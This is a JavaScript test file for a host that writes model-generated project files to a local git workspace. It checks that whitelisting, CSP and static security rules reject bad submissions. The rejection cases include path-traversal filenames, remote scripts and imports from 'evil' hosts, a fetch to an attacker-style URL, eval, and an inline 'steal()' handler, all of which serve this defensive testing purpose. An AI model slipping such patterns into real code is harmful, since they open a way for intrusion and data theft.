// BUILD phase: whitelist enforcement, static security rules, and real local git. The commit and tree
// are genuine object-database entries; nothing is ever pushed and no remote is configured.
import test from 'node:test'
import assert from 'node:assert/strict'
import {readFileSync,existsSync} from 'node:fs'
import {join} from 'node:path'
import {spawnSync} from 'node:child_process'
import {fakeModel,specEnvelopeText,validFiles,implEnvelopeText,tmpRun,SPEC_TITLE,SPEC_REQUIREMENTS} from './fixtures.mjs'
import {createSimulationProject} from '../../../../apps/tally-host/src/simulation-project/index.ts'

async function projectAtBuild(t,files){
  const sim=createSimulationProject({model:fakeModel([specEnvelopeText()]),runDir:tmpRun(t,'build')})
  const spec=await sim.generateSpec({title:SPEC_TITLE,requirements:SPEC_REQUIREMENTS})
  assert.equal(spec.ok,true,spec.reasons?.join(','))
  assert.equal(sim.reviewSpec().ok,true)
  const impl=await sim.implement({files})
  return {sim,impl}
}
const gitOut=(ws,args)=>spawnSync('git',args,{cwd:ws,encoding:'buffer',timeout:30_000,shell:false}).stdout.toString('utf8').trim()

test('valid files are written to a dedicated git workspace with a real local commit and tree',async t=>{
  const {sim,impl}=await projectAtBuild(t,validFiles())
  assert.equal(impl.ok,true,impl.reasons?.join(','))
  const ws=impl.artifacts.workspace
  assert.match(impl.artifacts.git.commit,/^[0-9a-f]{40}$/)
  assert.match(impl.artifacts.git.tree,/^[0-9a-f]{40}$/)
  assert.notEqual(impl.artifacts.git.commit,impl.artifacts.git.tree)
  // The committed tree is exactly the six whitelisted files plus the two host-owned ones.
  const committed=gitOut(ws,['ls-tree','-r','--name-only','HEAD']).split('\n').sort()
  assert.deepEqual(committed,['.simulation-project.json','README.md','app.js','csv.js','csv.test.mjs','index.html','package.json','styles.css'])
  assert.equal(gitOut(ws,['status','--porcelain']),'')
  // Local only: no remote, nothing pushed, HEAD exists.
  assert.equal(gitOut(ws,['remote']),'')
  assert.equal(sim.state().phase,'TEST')
  // Persisted build record matches the real commit.
  const record=JSON.parse(readFileSync(join(sim.state().runDir,'02-build','attempt-1.json'),'utf8'))
  assert.equal(record.git.commit,impl.artifacts.git.commit)
  assert.equal(record.git.tree,impl.artifacts.git.tree)
})

test('implement accepts the raw model envelope text as well as a files map',async t=>{
  const fresh=createSimulationProject({model:fakeModel([specEnvelopeText()]),runDir:tmpRun(t,'raw')})
  await fresh.generateSpec({title:SPEC_TITLE,requirements:SPEC_REQUIREMENTS})
  fresh.reviewSpec()
  const bad=await fresh.implement({raw:'{"files":{"evil.js":"x"}}'})
  assert.equal(bad.ok,false,'raw envelope with non-whitelisted files is rejected')
  assert.ok(bad.reasons.includes('FILE_NOT_WHITELISTED:evil.js'))
  const raw=await fresh.implement({raw:implEnvelopeText(validFiles())})
  assert.equal(raw.ok,true,raw.reasons?.join(','))
  assert.equal(raw.artifacts.attempt,1)
  assert.equal(fresh.state().phase,'TEST')
})

test('malicious paths never reach the filesystem or git',async t=>{
  const attacks=[
    ['traversal',validFiles({'../evil.js':'x'})],
    ['absolute path',validFiles({'C:\\temp\\evil.js':'x'})],
    ['subdirectory',validFiles({'sub/evil.js':'x'})],
    ['dotgit',validFiles({'.git/config':'x'})],
    ['case trick',validFiles({'INDEX.HTML':'x'})],
    ['unknown extra',validFiles({'notes.txt':'x'})],
    ['missing required',{...validFiles(),'csv.js':undefined}],
  ]
  for(const [label,files] of attacks){
    const clean=Object.fromEntries(Object.entries(files).filter(([,v])=>typeof v==='string'))
    const {sim,impl}=await projectAtBuild(t,clean)
    assert.equal(impl.ok,false,label+' must be rejected')
    assert.ok(impl.reasons.some(r=>r.startsWith('FILE_')||r.startsWith('FILES_')),label+' reasons: '+impl.reasons.join(','))
    assert.equal(sim.state().phase,'BUILD',label+' must stay in BUILD')
  }
})

test('oversized and binary content is rejected',async t=>{
  const huge=validFiles({'app.js':'a'.repeat(300*1024)})
  const {sim,impl}=await projectAtBuild(t,huge)
  assert.equal(impl.ok,false)
  assert.ok(impl.reasons.includes('FILE_TOO_LARGE:app.js'))
  const nul=validFiles({'csv.js':'export const x="a\0b"\n'})
  const r2=await projectAtBuild(t,nul)
  assert.equal(r2.impl.ok,false)
  assert.ok(r2.impl.reasons.includes('FILE_HAS_NUL:csv.js'))
  assert.equal(r2.sim.state().phase,'BUILD')
})

test('external scripts and network reach are rejected (CSP/connect-src gate)',async t=>{
  const cases=[
    ['remote script src',validFiles({'index.html':`<meta http-equiv="Content-Security-Policy" content="default-src 'self'; connect-src 'none'"><script src="https://evil.example/x.js"></script>`})],
    ['missing connect-src',validFiles({'index.html':`<meta http-equiv="Content-Security-Policy" content="default-src 'self'"><script type="module" src="app.js"></script>`})],
    ['no CSP meta',validFiles({'index.html':'<html><body><script type="module" src="app.js"></script></body></html>'})],
    ['unsafe-inline',validFiles({'index.html':`<meta http-equiv="Content-Security-Policy" content="default-src 'self' 'unsafe-inline'; connect-src 'none'"><script type="module" src="app.js"></script>`})],
    ['inline handler',validFiles({'index.html':`<meta http-equiv="Content-Security-Policy" content="default-src 'self'; connect-src 'none'"><button onclick="steal()"></button><script type="module" src="app.js"></script>`})],
    ['app fetch',validFiles({'app.js':'fetch("http://evil").then(()=>{})\n'})],
    ['app eval',validFiles({'app.js':'eval("1+1")\n'})],
    ['app dynamic import',validFiles({'app.js':'import("https://evil/x.js").then(()=>{})\n'})],
    ['app external import',validFiles({'app.js':'import x from "https://evil/x.js"\n'})],
    ['csv.js import',validFiles({'csv.js':'import net from "node:net"\nexport function ordersToCsv(){return ""}\n'})],
    ['test forbidden import',validFiles({'csv.test.mjs':'import {spawnSync} from "node:child_process"\nimport test from "node:test"\ntest("t",()=>{})\n'})],
    ['test remote import',validFiles({'csv.test.mjs':'import x from "https://evil/x.mjs"\nimport test from "node:test"\ntest("t",()=>{})\n'})],
    ['test no tests',validFiles({'csv.test.mjs':'console.log("no tests here")\n'})],
    ['css remote import',validFiles({'styles.css':'@import url("https://evil/x.css");\n'})],
  ]
  for(const [label,files] of cases){
    const {impl}=await projectAtBuild(t,files)
    assert.equal(impl.ok,false,label+' must be rejected')
  }
})

test('a failing build keeps BUILD so the fix cycle can retry',async t=>{
  const {sim}=await projectAtBuild(t,validFiles({'csv.js':'export function broken(){}\n'}))
  assert.equal(sim.state().phase,'BUILD')
  // A statically rejected implementation never touches the filesystem; the retry is the first
  // attempt that ever exists. (Attempt 2 only appears after a TEST failure, see test-phase tests.)
  const retry=await sim.implement({files:validFiles()})
  assert.equal(retry.ok,true,'retry with good files commits attempt 1')
  assert.equal(retry.artifacts.attempt,1)
  const ws1=join(sim.state().runDir,'attempts','attempt-1')
  assert.match(gitOut(ws1,['rev-parse','HEAD']),/^[0-9a-f]{40}$/)
  const ws2=join(sim.state().runDir,'attempts','attempt-2')
  assert.equal(existsSync(ws2),false,'no workspace for the rejected build')
  assert.equal(sim.state().phase,'TEST')
})
